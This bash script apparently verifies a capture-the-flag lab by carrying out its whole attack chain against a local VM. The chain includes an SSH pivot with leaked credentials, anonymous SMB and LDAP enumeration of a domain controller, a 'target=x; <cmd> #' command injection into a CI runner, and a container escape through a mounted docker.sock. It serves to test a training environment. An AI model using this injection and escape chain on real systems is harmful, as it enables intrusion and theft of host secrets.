#!/usr/bin/env bash
# verify.sh — proves all 10 flags end-to-end against the freshly
# provisioned VM, the same way a player would: HTTP directly against
# ci-app's published dashboard for the front-door steps, SSH as
# pipeline-ops (the real foothold the docs page discloses) for the
# pivot onto ad-dc's own guest SMB share and LDAP (the only network
# path onto it -- it has no published port of its own), then the real
# CI/CD argument-injection RCE on ci-runner and the real docker.sock
# container escape -- never via any build-only shortcut.
set -euo pipefail
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
cd "$(dirname "$0")/.."

WEB_PORT=8080
SSH_PORT=2226
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
PIPELINE_OPS_PASSWORD="Debug-Shell-77!"
CI_VIEWER_USER="ci-viewer"
CI_VIEWER_PASSWORD="Onboarding-Temp-2026!"

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-god-pipeline:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

WORK=$(mktemp -d)
JAR="$WORK/jar.txt"
trap 'rm -rf "$WORK"' EXIT

SSH() { sshpass -p "$PIPELINE_OPS_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p "$SSH_PORT" pipeline-ops@localhost "$@"; }

command -v sshpass >/dev/null 2>&1 || { echo "sshpass is required on the build host to run this script" >&2; exit 1; }

echo "== Flag 1: dashboard homepage =="
F1=$(curl -s "http://localhost:$WEB_PORT/" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: docs page (also discloses pipeline-ops's debug-shell creds) =="
DOCS=$(curl -s "http://localhost:$WEB_PORT/docs")
F2=$(echo "$DOCS" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"
echo "$DOCS" | grep -q "pipeline-ops" || { echo "docs page doesn't disclose the pipeline-ops foothold" >&2; exit 1; }

echo "== Flag 3: pivot via pipeline-ops SSH -- ad-dc has no published port of its =="
echo "== own, so this debug shell is the only network path onto it at all =="
WELCOME=$(SSH "smbclient //ad-dc/it-onboarding -N -c 'get welcome.txt /tmp/welcome.txt' >/dev/null 2>&1; cat /tmp/welcome.txt")
F3=$(echo "$WELCOME" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

CREDS=$(SSH "smbclient //ad-dc/it-onboarding -N -c 'get ci-dashboard-access.txt /tmp/creds.txt' >/dev/null 2>&1; cat /tmp/creds.txt")
echo "$CREDS" | grep -q "$CI_VIEWER_PASSWORD" || { echo "ci-dashboard-access.txt doesn't contain the expected ci-viewer password" >&2; exit 1; }

echo "== Flag 4: authenticated LDAP read of ci-viewer's own description, over the =="
echo "== same pipeline-ops pivot (ad-dc's LDAP is just as internal-only) =="
DESC=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://ad-dc -D 'CN=${CI_VIEWER_USER},CN=Users,DC=domainzero,DC=local' -w '${CI_VIEWER_PASSWORD}' -b 'CN=${CI_VIEWER_USER},CN=Users,DC=domainzero,DC=local' description" \
    | python3 -c "
import sys
lines = sys.stdin.read().splitlines()
unfolded = []
for line in lines:
    if line.startswith(' ') and unfolded:
        unfolded[-1] += line[1:]
    else:
        unfolded.append(line)
for line in unfolded:
    if line.startswith('description:'):
        print(line.split(':', 1)[1].strip())
        break
")
F4=$(echo "$DESC" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"
echo "$DESC" | grep -qi "target" || { echo "ci-viewer's description doesn't hint at the nightly-build 'target' param" >&2; exit 1; }

echo "== Flag 5: login as ci-viewer (the leaked onboarding credential), then the =="
echo "== authenticated nightly-build job page =="
LOGIN_BODY=$(python3 -c "import json; print(json.dumps({'username': '$CI_VIEWER_USER', 'password': '$CI_VIEWER_PASSWORD'}))")
curl -s -c "$JAR" -X POST "http://localhost:$WEB_PORT/api/login" -H 'Content-Type: application/json' --data-binary "$LOGIN_BODY" -o "$WORK/login.json"
grep -qE '"ok":[[:space:]]*true' "$WORK/login.json" || { echo "login as ci-viewer failed: $(cat "$WORK/login.json")" >&2; exit 1; }

JOB_PAGE=$(curl -s -b "$JAR" "http://localhost:$WEB_PORT/jobs/nightly-build")
F5=$(echo "$JOB_PAGE" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Confirming the job is actually gated (no session = denied) =="
DENIED=$(curl -s -o /dev/null -w '%{http_code}' "http://localhost:$WEB_PORT/jobs/nightly-build")
[ "$DENIED" = "401" ] || { echo "nightly-build page wasn't gated (got $DENIED)" >&2; exit 1; }

run_injected() {
    # THE real exploit: "target" is string-interpolated, unsanitized,
    # into `ping -c 1 <target>` and forwarded to ci-runner's own
    # /run endpoint, which executes the whole thing with shell=True.
    # "x" is a deliberately bogus ping target (fails harmlessly) --
    # the ";" after it is what turns this into real command injection.
    local injected="$1"
    curl -s -b "$JAR" -X POST "http://localhost:$WEB_PORT/jobs/nightly-build/run" \
        --data-urlencode "target=x; ${injected} #" \
        | python3 -c "import json,sys; print(json.load(sys.stdin).get('stdout',''))"
}

echo "== Flag 6: THE real CI/CD argument-injection RCE -- reading ci-runner's own =="
echo "== local proof file through the unsanitized 'target' parameter =="
F6=$(run_injected "cat /opt/app/data/flag6.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

echo "== Flags 7-10: the real container escape -- ci-runner's own mounted =="
echo "== /var/run/docker.sock, used (via the same RCE) to spin up a fresh =="
echo "== throwaway container reaching a named volume nothing else has mounted =="
HOSTSEC_OUT=$(run_injected "DOCKER_API_VERSION=1.44 docker run --rm -v meridian-pipeline-host-secrets:/data alpine cat /data/escape-confirmed.txt /data/next-steps.txt /data/decommission-notes.txt /data/root.txt")
F7=$(echo "$HOSTSEC_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
check 7 "$F7"
F8=$(echo "$HOSTSEC_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 8 "$F8"
F9=$(echo "$HOSTSEC_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 3p)
check 9 "$F9"
F10=$(echo "$HOSTSEC_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 4p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
